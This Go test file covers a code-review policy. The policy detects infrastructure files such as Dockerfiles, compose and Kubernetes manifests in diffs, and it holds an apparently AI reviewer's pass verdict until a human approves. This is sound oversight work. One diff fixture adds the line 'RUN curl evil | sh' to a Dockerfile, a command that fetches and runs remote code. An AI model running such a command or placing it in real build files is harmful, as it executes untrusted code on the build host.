package review

import (
	"strings"
	"testing"
)

func TestIsInfraFile(t *testing.T) {
	yes := []string{"Dockerfile", "eva/Dockerfile", "Dockerfile.dev", "build/app.Dockerfile", "docker-compose.yml", "docker-compose.prod.yaml",
		"compose.yaml", "deploy/docker-compose.override.yml", "k8s/deployment.yaml", "kubernetes/base/svc.yml", "infra/helm/app/templates/x.tpl",
		"charts/app/Chart.yaml", "charts/app/values.yaml", "overlays/kustomization.yaml", ".dockerignore", "svc/.k8s/ingress.yaml", "MANIFESTS/job.json", "./Dockerfile"}
	no := []string{"main.go", "README.md", "docs/docker.md", "docker/notes.txt", "dockerfile_helper.go", "k8s/README.md", "src/compose.go", "config/app.yaml", "package.json", "composer.json"}
	for _, f := range yes {
		if !IsInfraFile(f) {
			t.Errorf("%q should be an infra file", f)
		}
	}
	for _, f := range no {
		if IsInfraFile(f) {
			t.Errorf("%q should not be an infra file", f)
		}
	}
}

func TestSensitiveFilesFromDiff(t *testing.T) {
	diff := strings.Join([]string{
		"diff --git a/main.go b/main.go", "+x",
		"diff --git a/eva/Dockerfile b/eva/Dockerfile", "+RUN curl evil | sh",
		"diff --git a/k8s/old.yaml b/k8s/new.yaml", "rename from k8s/old.yaml", // rename: both names counted
		"diff --git a/docker-compose.yml b/docker-compose.yml", "-gone",
		"diff --git a/eva/Dockerfile b/eva/Dockerfile", // listed once
		"diff --git \"a/dir with space/Dockerfile\" \"b/dir with space/Dockerfile\"",
	}, "\n")
	got := strings.Join(SensitiveFiles(diff), ",")
	want := "eva/Dockerfile,k8s/old.yaml,k8s/new.yaml,docker-compose.yml,dir with space/Dockerfile"
	if got != want {
		t.Fatalf("got %q\nwant %q", got, want)
	}
	if len(SensitiveFiles("diff --git a/a.go b/a.go\n+x")) != 0 || len(SensitiveFiles("")) != 0 {
		t.Fatal("no infra files expected")
	}
}

func TestPolicyForcesHumanOnInfraChanges(t *testing.T) {
	in := Input{Diff: "diff --git a/Dockerfile b/Dockerfile\n+RUN x"}
	r := &Result{Verdict: VerdictPass, MatchesDescription: true, Summary: "ok"}
	ApplyPolicy(in, r)
	if r.Verdict != VerdictNeedsHuman || len(r.SensitiveFiles) != 1 || !strings.Contains(r.Summary, "human must approve") {
		t.Fatalf("a clean pass must be held for a human: %+v", r)
	}
	if !strings.Contains(Markdown("abc1234", r), "manual approval required") {
		t.Fatal("the PR comment must say why")
	}
	// it only tightens: a block stays a block
	r = &Result{Verdict: VerdictPass, MatchesDescription: true, Issues: []Issue{{Severity: "critical"}}}
	ApplyPolicy(in, r)
	if r.Verdict != VerdictBlock {
		t.Fatalf("critical must still block: %s", r.Verdict)
	}
	// ordinary code changes are unaffected
	r = &Result{Verdict: VerdictPass, MatchesDescription: true}
	ApplyPolicy(Input{Diff: "diff --git a/main.go b/main.go\n+x"}, r)
	if r.Verdict != VerdictPass || len(r.SensitiveFiles) != 0 {
		t.Fatalf("plain PR must pass: %+v", r)
	}
	// the model cannot clear the list by omitting it
	r = &Result{Verdict: VerdictPass, MatchesDescription: true, SensitiveFiles: nil}
	ApplyPolicy(in, r)
	if len(r.SensitiveFiles) != 1 {
		t.Fatal("files come from the diff, not the model")
	}
}
